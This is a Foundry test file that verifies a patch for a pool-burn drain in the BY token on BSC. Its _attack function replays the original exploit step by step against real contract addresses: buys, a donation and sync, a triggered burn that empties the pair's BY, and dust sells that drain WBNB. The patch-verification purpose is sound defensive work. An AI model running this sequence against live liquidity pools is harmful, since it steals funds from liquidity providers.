// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the BY token (BSC, June 2026) pool-burn drain.
//
// The fix (patch/fix.diff): _autoBurn() only ever burns BY held by the token contract
// itself. When that balance cannot cover the burn it returns (as it already did for
// allowPoolBurn = false); the `_burn(pool, remaining)` + `pair.sync()` path is removed.
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled with
// the on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2026-06-BYToken_exp --match-path test/BYToken_patch.sol -vv

interface IBYTokenP is IERC20 {
    function triggerAutoBurn() external;
    function lastBurnTimestamp() external view returns (uint256);
    function BURN_INTERVAL() external view returns (uint256);
    function DAILY_BURN_RATE() external view returns (uint256);
    function BURN_DENOMINATOR() external view returns (uint256);
    function STOP_BURN_SUPPLY() external view returns (uint256);
    function taxDistributor() external view returns (address);
}

/// Stand-in for BY's sell-tax distributor. anvil_state.json only holds the accounts the
/// vulnerable attack touched, and that run never reached distributeTax(), so the real
/// distributor has no code in the local state. Once the burn no longer empties the pool,
/// the attacker's final sell pays a profit tax and calls it; this stub accepts the BNB.
contract TaxDistributorStub {
    fallback() external payable {}
}

contract BYTokenPatchTest is Test {
    IBYTokenP constant BY = IBYTokenP(0x6f50cffEcd4e00EcF7E442774C08c089450B62Ca);
    IERC20 constant WBNBT = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IPancakePair constant PAIR = IPancakePair(0x1F358e18e0DB68FF33C2319C8DaD328eDF9B7059);
    IPancakeRouter constant ROUTER = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));

    string constant PATCHED_RUNTIME = "patch/runtime/0x6f50cffecd4e00ecf7e442774c08c089450b62ca.hex";

    // same constants as test/BYToken_exp.sol
    uint256 constant ATTACK_BLOCK = 102_329_719;
    uint256 constant FLASH_AMOUNT = 422_497e18;
    uint256 constant BUY1 = 7_098_440_043_949_538_042_178;
    uint256 constant DONATE = 32_754_957_105_274_843_900_451;
    uint256 constant BUY2 = 37_183_223_545_589_637_811_339;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", ATTACK_BLOCK - 1);
        vm.label(address(BY), "BY");
        vm.label(address(WBNBT), "WBNB");
        vm.label(address(PAIR), "BY/WBNB-Pair");
        vm.warp(BY.lastBurnTimestamp() + BY.BURN_INTERVAL() + 1);
    }

    function _applyPatch() internal {
        vm.etch(address(BY), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
        address distributor = BY.taxDistributor();
        if (distributor.code.length == 0) vm.etch(distributor, address(new TaxDistributorStub()).code);
    }

    function _reserves() internal view returns (uint256 rBY, uint256 rWBNB) {
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        (rBY, rWBNB) = PAIR.token0() == address(BY) ? (uint256(r0), uint256(r1)) : (uint256(r1), uint256(r0));
    }

    struct Run {
        uint256 pairWbnbBefore; // the real LP liquidity before the attack
        uint256 byReserveBeforeBurn;
        uint256 byReserveAfterBurn;
        uint256 wbnbBefore;
        uint256 wbnbFromDustSells; // WBNB the five 1-wei sells returned
        uint256 wbnbAfter;
    }

    /// The attack from test/BYToken_exp.sol (testExploit), step for step, as address(this).
    function _attack() internal returns (Run memory r) {
        r.pairWbnbBefore = WBNBT.balanceOf(address(PAIR));
        deal(address(WBNBT), address(this), FLASH_AMOUNT);
        r.wbnbBefore = WBNBT.balanceOf(address(this));

        WBNBT.approve(address(ROUTER), type(uint256).max);
        BY.approve(address(ROUTER), type(uint256).max);

        address[] memory wToBY = new address[](2);
        wToBY[0] = address(WBNBT);
        wToBY[1] = address(BY);
        address[] memory byToW = new address[](2);
        byToW[0] = address(BY);
        byToW[1] = address(WBNBT);
        uint256 dl = block.timestamp + 1000;

        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(BUY1, 0, wToBY, address(ROUTER), dl);
        WBNBT.transfer(address(PAIR), DONATE);
        PAIR.sync();
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(BUY2, 0, wToBY, address(this), dl);

        (r.byReserveBeforeBurn,) = _reserves();
        BY.triggerAutoBurn();
        (r.byReserveAfterBurn,) = _reserves();

        uint256 wbnbBeforeDust = WBNBT.balanceOf(address(this));
        for (uint256 i; i < 5; i++) {
            ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1, 0, byToW, address(this), dl);
        }
        r.wbnbFromDustSells = WBNBT.balanceOf(address(this)) - wbnbBeforeDust;
        uint256 byBal = BY.balanceOf(address(this));
        if (byBal > 0) {
            ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(byBal, 0, byToW, address(this), dl);
        }
        r.wbnbAfter = WBNBT.balanceOf(address(this));
    }

    /// Control: on the original code the burn wipes the pair's BY and the attacker drains the WBNB.
    function test_vulnerable_poolBurnDrainsPair() public {
        Run memory r = _attack();
        emit log_named_decimal_uint("vulnerable: pair BY reserve before burn", r.byReserveBeforeBurn, 18);
        emit log_named_decimal_uint("vulnerable: pair BY reserve after burn ", r.byReserveAfterBurn, 18);
        emit log_named_decimal_uint("vulnerable: WBNB returned by the five 1-wei sells", r.wbnbFromDustSells, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", r.wbnbAfter - r.wbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB left", WBNBT.balanceOf(address(PAIR)), 18);
        assertLt(r.byReserveAfterBurn, 1e18, "burn should empty the pool's BY");
        assertGt(r.wbnbAfter, r.wbnbBefore + 146e18, "attacker should drain ~146.6 WBNB");
    }

    /// Patched: the same attack burns nothing from the pair and loses the attacker money.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 lastBurnBefore = BY.lastBurnTimestamp();
        Run memory r = _attack();
        uint256 loss = r.wbnbBefore > r.wbnbAfter ? r.wbnbBefore - r.wbnbAfter : 0;
        emit log_named_decimal_uint("patched: pair BY reserve before burn", r.byReserveBeforeBurn, 18);
        emit log_named_decimal_uint("patched: pair BY reserve after burn ", r.byReserveAfterBurn, 18);
        emit log_named_uint("patched: WBNB wei returned by the five 1-wei sells", r.wbnbFromDustSells);
        emit log_named_decimal_uint("patched: attacker WBNB loss", loss, 18);
        emit log_named_decimal_uint("patched: pair WBNB before attack", r.pairWbnbBefore, 18);
        emit log_named_decimal_uint("patched: pair WBNB after attack ", WBNBT.balanceOf(address(PAIR)), 18);
        assertEq(r.byReserveAfterBurn, r.byReserveBeforeBurn, "burn must not touch the pair's BY");
        assertEq(BY.lastBurnTimestamp(), lastBurnBefore, "no burn was settled");
        assertLt(r.wbnbFromDustSells, 1e15, "1-wei sells no longer pull WBNB out of the pair");
        assertLe(r.wbnbAfter, r.wbnbBefore, "attacker must not profit");
        assertGe(WBNBT.balanceOf(address(PAIR)), r.pairWbnbBefore, "LPs' WBNB must stay in the pair");
    }

    /// Patched: the daily burn still works when the token contract holds the BY to burn,
    /// and it never moves the pair's reserves.
    function test_patched_autoBurnFromContractBalanceStillWorks() public {
        _applyPatch();
        uint256 supply = BY.totalSupply();
        uint256 burnAmount = (supply * BY.DAILY_BURN_RATE()) / BY.BURN_DENOMINATOR(); // 1 interval
        uint256 maxBurn = supply - BY.STOP_BURN_SUPPLY();
        if (burnAmount > maxBurn) burnAmount = maxBurn;
        assertGt(burnAmount, 0);

        // fund the token contract with exactly the burn amount (balance slot only)
        deal(address(BY), address(BY), burnAmount);
        (uint256 rBYBefore, uint256 rWBNBBefore) = _reserves();
        uint256 lastBurnBefore = BY.lastBurnTimestamp();

        vm.prank(makeAddr("anyone"));
        BY.triggerAutoBurn();

        (uint256 rBYAfter, uint256 rWBNBAfter) = _reserves();
        emit log_named_decimal_uint("patched: burned from contract balance", burnAmount, 18);
        assertEq(BY.balanceOf(address(BY)), 0, "contract balance burned");
        assertEq(BY.totalSupply(), supply - burnAmount, "supply reduced by the daily burn");
        assertEq(BY.lastBurnTimestamp(), lastBurnBefore + BY.BURN_INTERVAL(), "burn settled");
        assertEq(rBYAfter, rBYBefore, "pair BY reserve unchanged");
        assertEq(rWBNBAfter, rWBNBBefore, "pair WBNB reserve unchanged");
    }

    /// Patched: with too little BY in the contract the burn is skipped (and retried later),
    /// instead of taking the shortfall from the pair.
    function test_patched_insufficientContractBalanceSkipsBurn() public {
        _applyPatch();
        uint256 supply = BY.totalSupply();
        uint256 pairBY = BY.balanceOf(address(PAIR));
        uint256 lastBurnBefore = BY.lastBurnTimestamp();

        BY.triggerAutoBurn();

        assertEq(BY.totalSupply(), supply, "nothing burned");
        assertEq(BY.balanceOf(address(PAIR)), pairBY, "pair balance untouched");
        assertEq(BY.lastBurnTimestamp(), lastBurnBefore, "burn stays due");
    }
}
